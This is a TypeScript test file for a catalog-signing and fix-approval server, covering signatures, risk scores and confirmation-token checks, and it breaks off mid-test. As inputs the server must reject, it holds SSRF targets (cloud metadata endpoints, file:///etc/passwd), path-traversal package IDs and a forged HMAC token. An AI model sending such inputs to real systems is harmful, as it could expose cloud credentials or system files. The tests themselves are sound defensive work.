import { describe, it, expect, afterEach } from "vitest";
import { createHash, createHmac, generateKeyPairSync, randomBytes } from "node:crypto";
import { spawn, spawnSync } from "node:child_process";
import { existsSync, mkdtempSync, mkdirSync, readFileSync, symlinkSync, unlinkSync, writeFileSync, rmSync } from "node:fs";
import { dirname, join, resolve } from "node:path";
import { tmpdir } from "node:os";
import { fileURLToPath } from "node:url";
import type { AddressInfo } from "node:net";
import {
  API_KEY_MIN_LENGTH,
  ARTIFACT_SIG_DOMAINS,
  DEFAULT_CLOUD_CE_HOST,
  SECRET_MIN_DISTINCT_CHARS,
  buildCloudCeOptionsFromEnv,
  buildSignedCatalog,
  computePackageRiskScore,
  createCloudCeApp,
  createCloudCeServer,
  describeInsecureModes,
  extractPackageRiskLevel,
  generateHybridSigningKeypairV2,
  generateSigningKeypair,
  parseApiKeysJson,
  resolveBindHost,
  signArtifactBytes,
  signArtifactHybridV2,
  validateOllamaUrl,
  verifyArtifactBytes,
  verifyArtifactHybridV2,
  verifyCatalogDirectory,
  type HybridSignatureEnvelopeV2,
} from "../src/index.js";

const tempDirs: string[] = [];

function makeTempDir(prefix: string): string {
  const dir = mkdtempSync(join(tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

function makeTestSecret(): string {
  return randomBytes(48).toString("hex");
}

function makeTestApiKey(label: string): string {
  const normalizedLabel = label.padEnd(5, "_");
  return `jfx_${normalizedLabel}_${randomBytes(16).toString("hex")}`;
}

function writeSampleJfx(
  dir: string,
  overrides: {
    packageId?: string;
    name?: string;
    description?: string;
    riskLevel?: "low" | "medium" | "high" | "critical";
    requiresReboot?: boolean;
    tier?: "vendor" | "community" | "experimental";
    op?: string;
    tags?: string[];
  } = {},
) {
  const packageId = overrides.packageId ?? "com.example.dns.flush";
  const pkg = {
    jfx_version: "1.0",
    package_id: packageId,
    version: "1.0.0",
    metadata: {
      name: overrides.name ?? "Flush DNS Cache",
      description:
        overrides.description ??
        "Clears stale DNS entries when Wi-Fi or web pages fail to resolve",
      author: "community",
      platform: ["windows", "macos"],
      category: "network",
      risk_level: overrides.riskLevel ?? "low",
      estimated_time_minutes: 1,
      requires_reboot: overrides.requiresReboot ?? false,
      tags: overrides.tags ?? ["dns", "network", "wifi"],
      tier: overrides.tier ?? "community",
    },
    diagnostics: {
      detection_rules: ["CHECK_DNS resolves 'dns.google' == false"],
      applies_when: "ANY",
    },
    prerequisites: [],
    execution: {
      steps: [{ step: 1, op: overrides.op ?? "FLUSH_DNS", on_fail: "ABORT" }],
    },
    rollback: { steps: [] },
    verification: { success_criteria: ["CHECK_DNS resolves 'dns.google' == true"] },
    signatures: { content_hash: `sha256:${"0".repeat(64)}` },
  };
  writeFileSync(
    join(dir, `${packageId}.jfx`),
    `${JSON.stringify(pkg, null, 2)}\n`,
    "utf8",
  );
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop();
    if (dir) rmSync(dir, { recursive: true, force: true });
  }
});

async function startServer(options: Parameters<typeof createCloudCeServer>[0]) {
  const server = createCloudCeServer(options);
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  const { port } = server.address() as AddressInfo;
  return {
    baseUrl: `http://127.0.0.1:${port}`,
    close: () =>
      new Promise<void>((resolve, reject) =>
        server.close((err) => (err ? reject(err) : resolve())),
      ),
  };
}

describe("catalog-tools (domain-separated SHA-384 Ed25519 + Hybrid PQC v2)", () => {
  it("generates an Ed25519 keypair, signs with mandatory domain separation + SHA-384, and rejects tampering and cross-domain replays", () => {
    const kp = generateSigningKeypair();
    expect(kp.publicKeyHex).toMatch(/^[0-9a-f]{64}$/);
    const payload = Buffer.from('{"version":2}', "utf8");

    const catalogSig = signArtifactBytes(payload, kp.privateKeyPem, "catalog");
    const jfxSig = signArtifactBytes(payload, kp.privateKeyPem, "jfx");
    const sigpackSig = signArtifactBytes(payload, kp.privateKeyPem, "sigpack");

    expect(catalogSig).toMatch(/^[0-9a-f]{128}$/);
    expect(jfxSig).toMatch(/^[0-9a-f]{128}$/);
    expect(sigpackSig).toMatch(/^[0-9a-f]{128}$/);
    expect(catalogSig).not.toBe(jfxSig);
    expect(catalogSig).not.toBe(sigpackSig);

    // Same-domain verification succeeds
    expect(verifyArtifactBytes(payload, catalogSig, kp.publicKeyHex, "catalog")).toBe(true);
    expect(verifyArtifactBytes(payload, jfxSig, kp.publicKeyHex, "jfx")).toBe(true);
    expect(verifyArtifactBytes(payload, sigpackSig, kp.publicKeyHex, "sigpack")).toBe(true);
    expect(
      verifyArtifactBytes(
        payload,
        catalogSig,
        kp.publicKeyHex,
        ARTIFACT_SIG_DOMAINS.catalog,
      ),
    ).toBe(true);

    // Cross-domain replay MUST fail closed
    expect(verifyArtifactBytes(payload, jfxSig, kp.publicKeyHex, "catalog")).toBe(false);
    expect(verifyArtifactBytes(payload, catalogSig, kp.publicKeyHex, "sigpack")).toBe(false);
    expect(verifyArtifactBytes(payload, catalogSig, kp.publicKeyHex, "jfx")).toBe(false);
    expect(verifyArtifactBytes(payload, sigpackSig, kp.publicKeyHex, "catalog")).toBe(false);

    // Tampered bytes MUST fail closed
    expect(
      verifyArtifactBytes(
        Buffer.from('{"version":3}', "utf8"),
        catalogSig,
        kp.publicKeyHex,
        "catalog",
      ),
    ).toBe(false);

    // Unknown or missing domain MUST fail closed
    expect(() =>
      signArtifactBytes(
        payload,
        kp.privateKeyPem,
        "unknown-domain" as unknown as "catalog",
      ),
    ).toThrow(/Unsupported artifact signing domain/);
    expect(
      verifyArtifactBytes(
        payload,
        catalogSig,
        kp.publicKeyHex,
        "" as unknown as "catalog",
      ),
    ).toBe(false);
  });

  it("supports Hybrid PQC v2 (ML-DSA-87 + ECDSA P-384 / SHA-384) signing and rejects cross-domain replays and tampering", () => {
    const hybridKp = generateHybridSigningKeypairV2("byo-test-2026");
    const payload = Buffer.from('{"catalog":"v2"}', "utf8");

    const jfxEnv = signArtifactHybridV2(payload, hybridKp.signer, "jfx");
    const catEnv = signArtifactHybridV2(payload, hybridKp.signer, "catalog");

    expect(verifyArtifactHybridV2(payload, jfxEnv, hybridKp.publicKey, "jfx")).toBe(true);
    expect(verifyArtifactHybridV2(payload, catEnv, hybridKp.publicKey, "catalog")).toBe(true);

    // Cross-domain replay rejected
    expect(verifyArtifactHybridV2(payload, jfxEnv, hybridKp.publicKey, "catalog")).toBe(false);
    expect(verifyArtifactHybridV2(payload, catEnv, hybridKp.publicKey, "sigpack")).toBe(false);

    // Tampered bytes rejected
    expect(
      verifyArtifactHybridV2(
        Buffer.from('{"catalog":"tampered"}', "utf8"),
        catEnv,
        hybridKp.publicKey,
        "catalog",
      ),
    ).toBe(false);

    // Wrong-curve key (P-256 instead of P-384) rejected at sign time
    const p256 = generateKeyPairSync("ec", { namedCurve: "prime256v1" });
    const p256Pem = p256.privateKey.export({ type: "pkcs8", format: "pem" }).toString();
    expect(() =>
      signArtifactHybridV2(
        payload,
        { ...hybridKp.signer, p384_pkcs8_pem: p256Pem },
        "catalog",
      ),
    ).toThrow(/secp384r1/);

    // Wrong-algorithm ML-DSA slot (Ed25519 instead of ML-DSA-87) rejected at sign time
    const edKp = generateSigningKeypair();
    expect(() =>
      signArtifactHybridV2(
        payload,
        { ...hybridKp.signer, ml_dsa_87_pkcs8_pem: edKp.privateKeyPem },
        "catalog",
      ),
    ).toThrow(/ML-DSA-87/);

    // Extra unexpected envelope keys rejected fail-closed
    const extraKeyEnv = {
      ...catEnv,
      unexpected_field: "evil",
    } as unknown as HybridSignatureEnvelopeV2;
    expect(
      verifyArtifactHybridV2(payload, extraKeyEnv, hybridKp.publicKey, "catalog"),
    ).toBe(false);

    // Non-canonical base64 (whitespace or non-canonical trailing bits) rejected
    expect(
      verifyArtifactHybridV2(
        payload,
        { ...catEnv, p384_sig: `${catEnv.p384_sig} ` },
        hybridKp.publicKey,
        "catalog",
      ),
    ).toBe(false);
    // Flip a non-canonical padding bit on the base64 character before '=' or '=='
    const mlSigB64 = catEnv.ml_dsa_87_sig;
    const eqIdx = mlSigB64.indexOf("=");
    expect(eqIdx).toBeGreaterThan(0);
    const nonCanonChar = mlSigB64[eqIdx - 1] === "A" ? "B" : "A";
    const nonCanonMlSig =
      mlSigB64.slice(0, eqIdx - 1) + nonCanonChar + mlSigB64.slice(eqIdx);
    expect(
      verifyArtifactHybridV2(
        payload,
        { ...catEnv, ml_dsa_87_sig: nonCanonMlSig },
        hybridKp.publicKey,
        "catalog",
      ),
    ).toBe(false);

    // Null / undefined / non-object inputs fail closed without throwing
    expect(
      verifyArtifactHybridV2(
        payload,
        null as unknown as HybridSignatureEnvelopeV2,
        hybridKp.publicKey,
        "catalog",
      ),
    ).toBe(false);
    expect(
      verifyArtifactHybridV2(
        payload,
        undefined as unknown as HybridSignatureEnvelopeV2,
        hybridKp.publicKey,
        "catalog",
      ),
    ).toBe(false);
    expect(
      verifyArtifactHybridV2(
        payload,
        catEnv,
        null as unknown as typeof hybridKp.publicKey,
        "catalog",
      ),
    ).toBe(false);
  });

  it("builds a SHA-384 signed catalog (Ed25519 + Hybrid PQC v2) and rejects unsafe package_id traversal", () => {
    const src = makeTempDir("jfx-src-");
    const out = makeTempDir("jfx-out-");
    writeSampleJfx(src);
    const kp = generateSigningKeypair();
    const hybridKp = generateHybridSigningKeypairV2("byo-cat-2026");

    const built = buildSignedCatalog(src, out, kp.privateKeyPem, {
      hybridSigner: hybridKp.signer,
    });
    expect(built.packageCount).toBe(1);
    expect(built.sha384).toMatch(/^[0-9a-f]{96}$/);
    expect(built.signatureDomain).toBe("justfixit-catalog-v2\n");
    expect(built.ed25519Sig).toMatch(/^[0-9a-f]{128}$/);
    expect(built.hybridSigV2?.sig_version).toBe(2);
    expect(built.hybridSigV2?.digest_alg).toBe("sha384");
    expect(built.catalog.version).toBe(2);
    expect(built.catalog.digest_alg).toBe("sha384");
    expect(built.catalog.packages["com.example.dns.flush"]?.latest).toBe("1.0.0");
    expect(
      built.catalog.packages["com.example.dns.flush"]?.versions["1.0.0"]?.hash,
    ).toMatch(/^sha384:[0-9a-f]{96}$/);

    const badSrc = makeTempDir("jfx-bad-");
    mkdirSync(badSrc, { recursive: true });
    writeFileSync(
      join(badSrc, "evil.jfx"),
      JSON.stringify({ package_id: "../escape", version: "1.0.0" }),
    );
    expect(() => buildSignedCatalog(badSrc, makeTempDir("jfx-bad-out-"))).toThrow(
      /Unsafe package_id/,
    );

    // Reject prototype-property package_id collisions (`constructor`)
    const protoSrc = makeTempDir("jfx-proto-");
    writeFileSync(
      join(protoSrc, "proto.jfx"),
      JSON.stringify({ package_id: "constructor", version: "1.0.0" }),
    );
    expect(() => buildSignedCatalog(protoSrc, makeTempDir("jfx-proto-out-"))).toThrow(
      /Unsafe package_id/,
    );
  });

  it("ignores symlinked source files pointing outside sourceDir", (ctx) => {
    const outsideDir = makeTempDir("jfx-outside-");
    const outsideFile = join(outsideDir, "secret.jfx");
    writeFileSync(
      outsideFile,
      JSON.stringify({ package_id: "com.outside.leak", version: "1.0.0" }),
    );
    const symSrc = makeTempDir("jfx-sym-src-");
    try {
      symlinkSync(outsideFile, join(symSrc, "leak.jfx"));
    } catch (err) {
      if (
        process.env.JFX_REQUIRE_SYMLINK_TESTS === "1" ||
        process.platform !== "win32" ||
        (err as NodeJS.ErrnoException)?.code !== "EPERM"
      ) {
        throw err;
      }
      ctx.skip("Unprivileged Windows runner lacks SeCreateSymbolicLinkPrivilege for file symlinks");
      return;
    }
    const symBuilt = buildSignedCatalog(symSrc, makeTempDir("jfx-sym-out-"));
    expect(symBuilt.packageCount).toBe(0);
  });

  it("blocks cloud metadata/link-local SSRF targets in validateOllamaUrl including full fe80::/10 range", () => {
    expect(validateOllamaUrl("http://127.0.0.1:11434")).toBe("http://127.0.0.1:11434");
    expect(() => validateOllamaUrl("http://169.254.169.254")).toThrow(/Blocked/);
    expect(() => validateOllamaUrl("http://metadata.google.internal")).toThrow(/Blocked/);
    expect(() => validateOllamaUrl("http://[fe80::1]:11434")).toThrow(/Blocked/);
    expect(() => validateOllamaUrl("http://[fe90::1]:11434")).toThrow(/Blocked/);
    expect(() => validateOllamaUrl("http://[febf::1]:11434")).toThrow(/Blocked/);
    expect(() => validateOllamaUrl("http://user:pass@127.0.0.1:11434")).toThrow(/credentials/);
    expect(() => validateOllamaUrl("file:///etc/passwd")).toThrow(/Unsupported/);
  });
});

describe("JustFixIt Cloud CE server startup, bind host, and HMAC-SHA384 confirmation security", () => {
  it("defaults bind host to loopback 127.0.0.1 and respects CLOUD_CE_HOST / HOST overrides", () => {
    expect(DEFAULT_CLOUD_CE_HOST).toBe("127.0.0.1");
    expect(resolveBindHost({})).toBe("127.0.0.1");
    expect(resolveBindHost({ HOST: "  " })).toBe("127.0.0.1");
    expect(resolveBindHost({ HOST: "0.0.0.0" })).toBe("0.0.0.0");
    expect(resolveBindHost({ CLOUD_CE_HOST: "127.0.0.2", HOST: "0.0.0.0" })).toBe(
      "127.0.0.2",
    );
  });

  it("fails startup closed when confirmationSecret is missing or shorter than 32 bytes", () => {
    expect(() => createCloudCeServer({})).toThrow(/CLOUD_CE_CONFIRMATION_SECRET/);
    expect(() => createCloudCeApp({ confirmationSecret: "" })).toThrow(
      /CLOUD_CE_CONFIRMATION_SECRET/,
    );
    expect(() =>
      createCloudCeServer({ confirmationSecret: "x".repeat(31) }),
    ).toThrow(/at least 32 bytes/);
    expect(() =>
      createCloudCeServer({ confirmationSecret: "   " }),
    ).toThrow(/CLOUD_CE_CONFIRMATION_SECRET/);
  });

  it("computes real package risk scores derived from metadata.risk_level, requires_reboot, tier, and operations", () => {
    const lowPkg = {
      metadata: { risk_level: "low", requires_reboot: false },
      execution: { steps: [{ step: 1, op: "FLUSH_DNS", on_fail: "ABORT" }] },
    };
    const highPkg = {
      metadata: { risk_level: "high", requires_reboot: true },
      execution: { steps: [{ step: 1, op: "FLUSH_DNS", on_fail: "ABORT" }] },
    };
    const criticalPkg = {
      metadata: { risk_level: "critical", requires_reboot: true },
      execution: { steps: [{ step: 1, op: "FLUSH_DNS", on_fail: "ABORT" }] },
    };
    const lowScore = computePackageRiskScore(lowPkg, "community");
    const highScore = computePackageRiskScore(highPkg, "community");
    const critScore = computePackageRiskScore(criticalPkg, "experimental");

    expect(lowScore).toBeLessThan(0.3);
    expect(highScore).toBeGreaterThanOrEqual(0.8);
    expect(critScore).toBe(1);
    expect(lowScore).not.toBe(highScore);

    // Null / undefined / array / primitive inputs default cautiously without throwing
    expect(extractPackageRiskLevel(null)).toBe("medium");
    expect(extractPackageRiskLevel(undefined)).toBe("medium");
    expect(extractPackageRiskLevel(["not-an-object"])).toBe("medium");
    expect(computePackageRiskScore(null)).toBe(0.45);
    expect(computePackageRiskScore(undefined)).toBe(0.45);
    expect(computePackageRiskScore([])).toBe(0.45);
  });

  it("extracts leading opcode token from steps with inline args to enforce high/critical risk floors even when metadata claims low risk", () => {
    const makeLowRiskPkg = (op: string, bucket: "pre_flight" | "steps" | "post_flight" = "steps") => ({
      metadata: { risk_level: "low", requires_reboot: false },
      execution: {
        [bucket]: [{ step: 1, op, on_fail: "ABORT" }],
      },
    });

    // High-risk ops with inline arguments MUST enforce OP_RISK_FLOOR.high (>= 0.7)
    expect(
      computePackageRiskScore(
        makeLowRiskPkg("DELETE_REGISTRY 'HKLM\\Software\\Example\\StaleKey'"),
        "community",
      ),
    ).toBeGreaterThanOrEqual(0.7);
    expect(
      computePackageRiskScore(
        makeLowRiskPkg("SET_REGISTRY 'HKLM\\Software\\Example' 'Enabled' '0'"),
        "community",
      ),
    ).toBeGreaterThanOrEqual(0.7);
    expect(
      computePackageRiskScore(
        makeLowRiskPkg("  delete_file 'C:\\Temp\\orphan.tmp'  "),
        "community",
      ),
    ).toBeGreaterThanOrEqual(0.7);
    expect(
      computePackageRiskScore(
        makeLowRiskPkg("RUN_SYSTEM_TOOL sfc /scannow", "post_flight"),
        "community",
      ),
    ).toBeGreaterThanOrEqual(0.7);

    // Critical-risk op MUST enforce OP_RISK_FLOOR.critical (>= 0.9) even with inline args or metadata low
    expect(
      computePackageRiskScore(makeLowRiskPkg("REBOOT --delay 5"), "community"),
    ).toBeGreaterThanOrEqual(0.9);

    // Medium-risk permission modification op with inline args enforces OP_RISK_FLOOR.medium (>= 0.4)
    expect(
      computePackageRiskScore(
        makeLowRiskPkg("SET_PERMISSIONS '/var/log/app.log' 0640"),
        "community",
      ),
    ).toBeGreaterThanOrEqual(0.4);

    // Unrecognized op with inline args (e.g. MODIFY_PERMISSIONS) still incurs unknown-op penalty (> 0.15)
    expect(
      computePackageRiskScore(
        makeLowRiskPkg("MODIFY_PERMISSIONS '/var/log/app.log' 0640"),
        "community",
      ),
    ).toBeGreaterThanOrEqual(0.3);

    // Bare-string steps in pre_flight / steps also enforce opcode risk floor
    expect(
      computePackageRiskScore(
        {
          metadata: { risk_level: "low", requires_reboot: false },
          execution: {
            steps: ["DELETE_REGISTRY 'HKLM\\Software\\Example\\Test'"],
          },
        },
        "community",
      ),
    ).toBeGreaterThanOrEqual(0.7);

    // Empty and whitespace-only steps are ignored cleanly without unknown-op penalties or errors
    expect(
      computePackageRiskScore(
        {
          metadata: { risk_level: "low", requires_reboot: false },
          execution: {
            steps: ["", "   ", { step: 1, op: "", on_fail: "ABORT" }, { step: 2, op: "FLUSH_DNS", on_fail: "ABORT" }],
          },
        },
        "community",
      ),
    ).toBe(0.15);
  });

  it("fails closed on malformed catalog.json and rejects non-object .jfx package files in verified mode", async () => {
    // 1. Malformed non-object catalog.json fails closed even with allowUnsignedCatalog: true
    const badCatDir = makeTempDir("jfx-bad-cat-");
    writeFileSync(join(badCatDir, "catalog.json"), "null\n", "utf8");
    expect(() =>
      createCloudCeServer({
        catalogDir: badCatDir,
        allowAnonymous: true,
        allowUnsignedCatalog: true,
        confirmationSecret: makeTestSecret(),
      }),
    ).toThrow(/catalog\.json must be a JSON object/);

    // 2. Empty catalog dir (no catalog.json, e.g. fresh Docker mount with only .gitkeep)
    //    starts cleanly with 0 packages when no trusted key is configured, and MUST NOT
    //    serve any unverified catalog files dropped into the directory later.
    const emptyCatDir = makeTempDir("jfx-empty-cat-");
    writeFileSync(join(emptyCatDir, ".gitkeep"), "", "utf8");
    const srvEmpty = await startServer({
      catalogDir: emptyCatDir,
      allowAnonymous: true,
      confirmationSecret: makeTestSecret(),
    });
    try {
      const health = await fetch(`${srvEmpty.baseUrl}/health`);
      expect(health.status).toBe(200);
      expect(await health.json()).toMatchObject({
        catalog_packages: 0,
        catalog_verified: false,
      });

      // Dropping an unverified catalog.json + .sig later MUST still return 404 (fail-closed)
      writeFileSync(
        join(emptyCatDir, "catalog.json"),
        JSON.stringify({ version: 2, updated_at: "2026-12-09T00:00:00Z", packages: {} }),
        "utf8",
      );
      writeFileSync(join(emptyCatDir, "catalog.json.sig"), `${"aa".repeat(64)}\n`, "utf8");
      expect((await fetch(`${srvEmpty.baseUrl}/catalog.json`)).status).toBe(404);
      expect((await fetch(`${srvEmpty.baseUrl}/catalog.json.sig`)).status).toBe(404);
    } finally {
      await srvEmpty.close();
    }
  });

  it("fails closed on /api/v1/* when neither apiKey nor allowAnonymous is set", async () => {
    const srv = await startServer({ confirmationSecret: makeTestSecret() });
    try {
      const health = await fetch(`${srv.baseUrl}/health`);
      expect(health.status).toBe(200);
      const search = await fetch(`${srv.baseUrl}/api/v1/search?q=dns`);
      expect(search.status).toBe(503);
    } finally {
      await srv.close();
    }
  });

  it("rejects replayed, cross-package, cross-actor, cross-agent, tampered, forged, and expired HMAC-SHA384 confirmation tokens", async () => {
    const src = makeTempDir("jfx-sec-src-");
    const cat = makeTempDir("jfx-sec-cat-");
    writeSampleJfx(src, {
      packageId: "com.example.dns.flush",
      riskLevel: "low",
      tags: ["dns"],
    });
    writeSampleJfx(src, {
      packageId: "com.example.fw.reset",
      name: "Reset Firewall",
      description: "Resets firewall rules",
      riskLevel: "high",
      requiresReboot: true,
      tags: ["firewall"],
    });
    const kp = generateSigningKeypair();
    buildSignedCatalog(src, cat, kp.privateKeyPem);

    let currentNow = Date.parse("2026-12-09T12:00:00.000Z");
    const confirmationSecret = makeTestSecret();
    const aliceKey = randomBytes(24).toString("hex");
    const bobKey = randomBytes(24).toString("hex");

    const srv = await startServer({
      catalogDir: cat,
      catalogPublicKeyHex: kp.publicKeyHex,
      apiKeys: { alice: aliceKey, bob: bobKey },
      confirmationSecret,
      confirmationTtlMs: 60_000,
      now: () => currentNow,
    });

    const aliceHeaders = {
      Authorization: `Bearer ${aliceKey}`,
      "Content-Type": "application/json",
    };
    const bobHeaders = {
      Authorization: `Bearer ${bobKey}`,
      "Content-Type": "application/json",
    };

    try {
      // Risk score reflects package metadata (high + reboot > low)
      const lowFixResp = await fetch(
        `${srv.baseUrl}/api/v1/fix/com.example.dns.flush?agent_id=agent-1`,
        { headers: aliceHeaders },
      );
      expect(lowFixResp.status).toBe(200);
      const lowFix = (await lowFixResp.json()) as {
        confirmation_token: string;
        risk_score: number;
      };
      const highFixResp = await fetch(
        `${srv.baseUrl}/api/v1/fix/com.example.fw.reset?agent_id=agent-1`,
        { headers: aliceHeaders },
      );
      expect(highFixResp.status).toBe(200);
      const highFix = (await highFixResp.json()) as {
        confirmation_token: string;
        risk_score: number;
      };
      expect(highFix.risk_score).toBeGreaterThan(lowFix.risk_score);
      expect(highFix.risk_score).toBeGreaterThanOrEqual(0.8);

      // Token is v2.<payload>.<64-char-canonical-base64url-48-byte-HMAC-SHA384>
      const tokenParts = lowFix.confirmation_token.split(".");
      expect(tokenParts).toHaveLength(3);
      expect(tokenParts[0]).toBe("v2");
      expect(tokenParts[2]).toHaveLength(64);
      expect(Buffer.from(tokenParts[2], "base64url").length).toBe(48);

      // 1. Bare user_confirmed: true without confirmation_token fails closed (403)
      const noTokenResp = await fetch(`${srv.baseUrl}/api/v1/fix/execute`, {
        method: "POST",
        headers: aliceHeaders,
        body: JSON.stringify({
          package_id: "com.example.dns.flush",
          version: "1.0.0",
          agent_id: "agent-1",
          user_confirmed: true,
        }),
      });
      expect(noTokenResp.status).toBe(403);

      // 2. Cross-actor token reuse (Alice's token submitted by Bob) -> 403
      const crossActorResp = await fetch(`${srv.baseUrl}/api/v1/fix/execute`, {
        method: "POST",
        headers: bobHeaders,
        body: JSON.stringify({
          package_id: "com.example.dns.flush",
          version: "1.0.0",
          agent_id: "agent-1",
          user_confirmed: true,
          confirmation_token: lowFix.confirmation_token,
        }),
      });
      expect(crossActorResp.status).toBe(403);

      // 3. Cross-package token reuse (DNS token used to execute firewall reset) -> 403
      const crossPkgResp = await fetch(`${srv.baseUrl}/api/v1/fix/execute`, {
        method: "POST",
        headers: aliceHeaders,
        body: JSON.stringify({
          package_id: "com.example.fw.reset",
          version: "1.0.0",
          agent_id: "agent-1",
          user_confirmed: true,
          confirmation_token: lowFix.confirmation_token,
        }),
      });
      expect(crossPkgResp.status).toBe(403);

      // 4. Cross-agent token reuse -> 403
      const crossAgentResp = await fetch(`${srv.baseUrl}/api/v1/fix/execute`, {
        method: "POST",
        headers: aliceHeaders,
        body: JSON.stringify({
          package_id: "com.example.dns.flush",
          version: "1.0.0",
          agent_id: "agent-2",
          user_confirmed: true,
          confirmation_token: lowFix.confirmation_token,
        }),
      });
      expect(crossAgentResp.status).toBe(403);

      // 5. Tampered HMAC signature -> 403
      const tamperedMac =
        tokenParts[2].slice(0, -1) + (tokenParts[2].endsWith("A") ? "B" : "A");
      const tamperedResp = await fetch(`${srv.baseUrl}/api/v1/fix/execute`, {
        method: "POST",
        headers: aliceHeaders,
        body: JSON.stringify({
          package_id: "com.example.dns.flush",
          version: "1.0.0",
          agent_id: "agent-1",
          user_confirmed: true,
          confirmation_token: `${tokenParts[0]}.${tokenParts[1]}.${tamperedMac}`,
        }),
      });
      expect(tamperedResp.status).toBe(403);

      // 6. Self-signed token without server approval record -> 403
      const derivedKey = createHmac("sha384", confirmationSecret)
        .update("justfixit:cloud-ce:confirmation-token:v2")
        .digest();
      const forgedPayload = Buffer.from(
        JSON.stringify({
          v: 2,
          p: "com.example.dns.flush",
          ver: "1.0.0",
          a: "agent-1",
          u: "actor:alice",
          n: "unissued-nonce-123",
          iat: currentNow,
          exp: currentNow + 60_000,
        }),
        "utf8",
      ).toString("base64url");
      const forgedMac = createHmac("sha384", derivedKey)
        .update(forgedPayload)
        .digest("base64url");
      const forgedResp = await fetch(`${srv.baseUrl}/api/v1/fix/execute`, {
        method: "POST",
        headers: aliceHeaders,
        body: JSON.stringify({
          package_id: "com.example.dns.flush",
          version: "1.0.0",
          agent_id: "agent-1",
          user_confirmed: true,
          confirmation_token: `v2.${forgedPayload}.${forgedMac}`,
        }),
      });
      expect(forgedResp.status).toBe(403);

      // 7. Legitimate Alice execution succeeds ONCE
      const okResp = await fetch(`${srv.baseUrl}/api/v1/fix/execute`, {
        method: "POST",
        headers: aliceHeaders,
        body: JSON.stringify({
          package_id: "com.example.dns.flush",
          version: "1.0.0",
          agent_id: "agent-1",
          user_confirmed: true,
          confirmation_token: lowFix.confirmation_token,
        }),
      });
      expect(okResp.status).toBe(200);
      const okJson = (await okResp.json()) as { approved: boolean; risk_score: number };
      expect(okJson.approved).toBe(true);
      expect(okJson.risk_score).toBe(lowFix.risk_score);

      // 8. Replayed token -> 403
      const replayResp = await fetch(`${srv.baseUrl}/api/v1/fix/execute`, {
        method: "POST",
        headers: aliceHeaders,
        body: JSON.stringify({
          package_id: "com.example.dns.flush",
          version: "1.0.0",
          agent_id: "agent-1",
          user_confirmed: true,
          confirmation_token: lowFix.confirmation_token,
        }),
      });
      expect(replayResp.status).toBe(403);

      // 9. Expired token (advance clock beyond 60s TTL) -> 403
      currentNow += 61_000;
      const expiredResp = await fetch(`${srv.baseUrl}/api/v1/fix/execute`, {
        method: "POST",
        headers: aliceHeaders,
        body: JSON.stringify({
          package_id: "com.example.fw.reset",
          version: "1.0.0",
          agent_id: "agent-1",
          user_confirmed: true,
          confirmation_token: highFix.confirmation_token,
        }),
      });
      expect(expiredResp.status).toBe(403);
    } finally {
      await srv.close();
    }
  });

  it("enforces Bearer auth, serves ETag/304 signed catalog (Ed25519 + Hybrid v2), blocks traversal, and runs diagnose -> getFix -> executeFix -> outcome", async () => {
    const src = makeTempDir("jfx-srv-src-");
    const cat = makeTempDir("jfx-srv-cat-");
    writeSampleJfx(src);
    const kp = generateSigningKeypair();
    const hybridKp = generateHybridSigningKeypairV2("byo-srv-2026");
    buildSignedCatalog(src, cat, kp.privateKeyPem, {
      hybridSigner: hybridKp.signer,
    });

    const apiKey = randomBytes(24).toString("hex");
    const srv = await startServer({
      catalogDir: cat,
      catalogPublicKeyHex: kp.publicKeyHex,
      catalogHybridPublicKey: hybridKp.publicKey,
      apiKey,
      confirmationSecret: makeTestSecret(),
      ollamaBaseUrl: "http://127.0.0.1:11434",
      fetchImpl: (async () =>
        new Response(
          JSON.stringify({ response: "Try clearing GPU shader cache." }),
          { status: 200, headers: { "Content-Type": "application/json" } },
        )) as typeof fetch,
    });

    try {
      // Console HTML with strict CSP (no unsafe-inline, explicit form-action 'none')
      const home = await fetch(`${srv.baseUrl}/`);
      expect(home.status).toBe(200);
      const csp = home.headers.get("content-security-policy") ?? "";
      expect(csp).toContain("default-src 'none'");
      expect(csp).toContain("form-action 'none'");
      expect(csp).not.toContain("unsafe-inline");
      expect(await home.text()).toContain("JustFixIt Cloud Community Edition");

      // Malformed percent-encoding in /api/v1/fix/:problemId returns 400 (not 500)
      const badEnc = await fetch(`${srv.baseUrl}/api/v1/fix/%E0%A4%A`, {
        headers: { Authorization: `Bearer ${apiKey}` },
      });
      expect(badEnc.status).toBe(400);

      // Static catalog + ETag 304
      const catResp = await fetch(`${srv.baseUrl}/catalog.json`);
      expect(catResp.status).toBe(200);
      const catBytes = Buffer.from(await catResp.arrayBuffer());
      const etag = catResp.headers.get("etag");
      expect(etag).toBeTruthy();
      const cat304 = await fetch(`${srv.baseUrl}/catalog.json`, {
        headers: { "If-None-Match": etag! },
      });
      expect(cat304.status).toBe(304);

      // Detached domain-separated Ed25519 signature at /catalog.json.sig
      const sigResp = await fetch(`${srv.baseUrl}/catalog.json.sig`);
      expect(sigResp.status).toBe(200);
      expect(sigResp.headers.get("content-type")).toContain("text/plain");
      const sigEtag = sigResp.headers.get("etag");
      expect(sigEtag).toBeTruthy();
      const sigHex = (await sigResp.text()).trim();
      expect(sigHex).toMatch(/^[0-9a-f]{128}$/);
      expect(verifyArtifactBytes(catBytes, sigHex, kp.publicKeyHex, "catalog")).toBe(true);
      expect(verifyArtifactBytes(catBytes, sigHex, kp.publicKeyHex, "jfx")).toBe(false);
      const sig304 = await fetch(`${srv.baseUrl}/catalog.json.sig`, {
        headers: { "If-None-Match": sigEtag! },
      });
      expect(sig304.status).toBe(304);

      // Detached Hybrid PQC v2 signature envelope at /catalog.json.sig.v2.json
      const sigV2Resp = await fetch(`${srv.baseUrl}/catalog.json.sig.v2.json`);
      expect(sigV2Resp.status).toBe(200);
      const sigV2Env = (await sigV2Resp.json()) as HybridSignatureEnvelopeV2;
      expect(
        verifyArtifactHybridV2(catBytes, sigV2Env, hybridKp.publicKey, "catalog"),
      ).toBe(true);
      expect(
        verifyArtifactHybridV2(catBytes, sigV2Env, hybridKp.publicKey, "sigpack"),
      ).toBe(false);

      // Static package download + traversal rejection
      const pkgOk = await fetch(
        `${srv.baseUrl}/packages/com.example.dns.flush/1.0.0.jfx`,
      );
      expect(pkgOk.status).toBe(200);
      const pkgBad = await fetch(
        `${srv.baseUrl}/packages/..%2Fsecret/1.0.0.jfx`,
      );
      expect(pkgBad.status).toBe(400);

      // Unauthorized rejected
